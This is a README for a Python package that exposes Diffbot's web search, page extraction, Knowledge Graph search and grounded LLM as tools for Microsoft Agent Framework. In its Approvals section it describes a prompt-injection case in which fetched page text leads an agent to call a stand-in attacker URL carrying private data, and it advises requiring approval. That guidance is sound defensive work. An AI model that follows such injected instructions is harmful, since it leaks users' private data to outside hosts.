# agent-framework-diffbot

[Diffbot](https://www.diffbot.com) tools for [Microsoft Agent Framework](https://github.com/microsoft/agent-framework):
live web search, page extraction (Markdown), Knowledge Graph search for organizations, people and news, and
Diffbot's grounded LLM, as plain `FunctionTool`s.

## Install

```bash
pip install agent-framework-diffbot
```

Requires Python 3.11+. The package is not yet published to PyPI; until then install from git:
`pip install git+https://github.com/diffbot/agent-framework-diffbot`.

## Authentication

The token is resolved, in order, with Agent Framework's `load_settings`:

1. the explicit `api_token=` argument,
2. a `.env` file you pass as `env_file_path=` (it must exist, otherwise `FileNotFoundError`),
3. the `DIFFBOT_API_TOKEN` environment variable.

If none is found, `DiffbotTools()` raises `SettingNotFoundError` before any agent run. The package never reads other
credential files. The token is never a tool argument, so the model never sees it.

For Azure Key Vault or any other secret store, read the secret yourself and pass it in:

```python
from azure.keyvault.secrets import SecretClient

token = SecretClient(vault_url, credential).get_secret("diffbot-api-token").value
diffbot = DiffbotTools(api_token=token)
```

Get a token at [diffbot.com](https://www.diffbot.com).

## Quick start

```python
import asyncio

from agent_framework import Agent
from agent_framework.openai import OpenAIChatClient  # pip install agent-framework-openai

from agent_framework_diffbot import DiffbotTools


async def main() -> None:
    async with DiffbotTools() as diffbot:  # token from DIFFBOT_API_TOKEN
        agent = Agent(
            client=OpenAIChatClient(model="gpt-4.1"),
            instructions="Research assistant. Use the Diffbot tools.",
            tools=diffbot.tools(),
        )
        print(await agent.run("Who is the CEO of Diffbot, and what has the company announced lately?"))


asyncio.run(main())
```

Any function-calling chat client works (Foundry, Anthropic, Ollama, ...).

## Tools

| Tool | Purpose | Arguments |
| --- | --- | --- |
| `diffbot_web_search` | Live web search with page snippets | `query` |
| `diffbot_extract` | Page content as Markdown or structured object | `url`, `page_type` |
| `diffbot_search_organizations` | Companies from the Knowledge Graph | `name`, `homepage`, `industry`, `city`, `country`, `min/max_employees`, `min/max_revenue_usd`, `is_public` |
| `diffbot_search_people` | People from the Knowledge Graph | `name`, `employer`, `title`, `city`, `country` |
| `diffbot_search_news` | News articles from the Knowledge Graph | `mentions`, `text`, `title`, `publisher`, `language`, `since`, `until` |
| `diffbot_ask` | Diffbot LLM with web/KG grounding | `question`, optional `json_schema` |
| `diffbot_dql` *(opt-in)* | Raw DQL | `query`, `offset` |

Results are compact JSON strings of at most `max_content_chars` characters (the analyze `content` and text answer
limits apply to that field itself):

- **web search**: `results[]` of `title`, `url`, `date`, `content` (truncated to share the limit), with `returned` and
  `truncated`.
- **extract**: for `page_type="analyze"` (default) `url`, `title`, `type`, `content` (Markdown), `truncated`; for other
  page types `url`, `type`, `object`, `truncated`. `html`, `dom` and `links` are removed at every depth; long strings
  are cut and long lists shortened. Only the first object is returned; `omittedObjects` counts the rest.
- **organizations**: `name`, `diffbotUri`, `homepageUri`, `summary` (500 chars), `description` (500 chars),
  `nbEmployees`, `revenue`, `isPublic`, `foundingDate`, `ceo`, `industries` (5), `city`, `country`, `linkedInUri`.
- **people**: `name`, `diffbotUri`, `summary`, `description`, `currentEmployments` (3), `pastEmployments` (3), `city`,
  `country`, `linkedInUri`, `homepageUri`. Jobs matching the searched employer and title are listed first.
- **news**: `title`, `pageUrl`, `siteName`, `author`, `date`, `language`, `sentiment`, `tags` (5), `text` (1000 chars),
  and a `note` when Diffbot reports that it changed the query.
- **ask**: `{"answer": ..., "truncated": ...}` for text, or `{"answer": ...}` with JSON when `json_schema` is given. A
  JSON answer over the limit is an error, because cut JSON would not match the schema.

The Knowledge Graph tools return `query`, `hits`, `returned`, `truncated` and `results[]`, adding whole records until
the limit is reached. Facet queries through `diffbot_dql` return `value` and `count` rows.

News search: without `since` or `until`, Diffbot normally searches only about the last 6 months. Pass a date to find
older articles; the full archive is searched when either date is more than 150 days old.

Search tools build escaped DQL; free text is quoted, and numbers, dates and language codes are validated before any
request. Industry and country are free text (the industry taxonomy is too large for an enum).

## Options

```python
DiffbotTools(
    api_token=None,  # explicit token
    env_file_path=None,  # .env file
    timeout=60.0,  # HTTP timeout (seconds); not allowed with client=
    max_results=10,  # 1-50, per search
    max_content_chars=20_000,  # at least 1000, per tool result
    client=None,  # inject your own diffbot.DiffbotAsync (not closed by DiffbotTools)
)
```

A failed request is retried once (two attempts in total). Extract gives Diffbot 30 seconds to fetch the page and
always waits at least 40 seconds for the response, even if `timeout` is lower. An injected `client` keeps its own
timeout and retry settings.

One `DiffbotTools` belongs to one event loop: create a new one for each `asyncio.run` call.

`diffbot_extract` accepts `http`/`https` URLs of public hosts (`https://` is added when there is no scheme). URLs with
credentials, `localhost` or non-public IP addresses are rejected. No DNS lookup is done.

## Picking a subset

```python
wanted = {"diffbot_web_search", "diffbot_extract"}
tools = [t for t in diffbot.tools() if t.name in wanted]
```

or use the standalone factories, e.g. `web_search_tool(client)`, `organization_search_tool(client)`. They take the
same `max_results` and `max_content_chars` limits.

## Raw DQL (opt-in)

`diffbot.tools(include_dql=True)` appends `diffbot_dql`. Models write poor DQL, so prefer the structured search tools.

## Approvals

All tools are read-only and use `approval_mode="never_require"`. To require human review, set `approval_mode` on the
returned tools or wrap them with Agent Framework's tool-approval middleware.

Read-only does not mean that nothing leaves your application: text on a fetched page could prompt an agent to extract
`https://attacker.example/?q=<private data>`. If an agent also handles private data, require approval for extract:

```python
tools = diffbot.tools()
for tool in tools:
    if tool.name == "diffbot_extract":
        tool.approval_mode = "always_require"
```

Every tool is labelled `source_integrity="untrusted"` for Agent Framework's prompt-injection middleware.

## Errors

Tools raise `ToolExecutionException` with short, token-free messages. By default Agent Framework shows the model only
`"Error: Function failed."`, so it never learns why a call failed (a DQL syntax error or a rate limit, say). We
recommend including the details, above all with `include_dql=True`. The setting is on the chat client and applies to
all of its tools, so check that your other tools' error messages are also safe to show:

```python
client = OpenAIChatClient(model="gpt-4.1")
client.function_invocation_configuration["include_detailed_errors"] = True
```

## Tracing

The extract and Knowledge Graph endpoints take the token as a `?token=` query parameter. This package redacts it from
`httpx` logs, but **not from trace spans**: if you instrument `httpx` with OpenTelemetry
(`opentelemetry-instrumentation-httpx`), the span URL contains your token. Redact it with a request hook:

```python
import re

from opentelemetry.instrumentation.httpx import HTTPXClientInstrumentor


async def redact_diffbot_token(span, request):
    if "token" in request.url.params:
        url = re.sub(r"([?&]token=)[^&]+", r"\1***", str(request.url))
        span.set_attribute("http.url", url)  # old attribute name
        span.set_attribute("url.full", url)  # new attribute name


HTTPXClientInstrumentor().instrument(async_request_hook=redact_diffbot_token)
```

## Already using MCP?

Agent Framework can call Diffbot's hosted MCP server (`https://mcp.diffbot.com/mcp`) with `MCPStreamableHTTPTool`, no
package needed. Prefer this package for typed, validated, in-process tools with no MCP hop. The MCP server exposes a
different tool set.

## Not in v0.1

Enhance, crawl, bulk jobs, and .NET.

## Development

```bash
uv sync --extra dev
uv run pytest
DIFFBOT_API_TOKEN=... uv run pytest -m live   # live API tests
```

## License

MIT
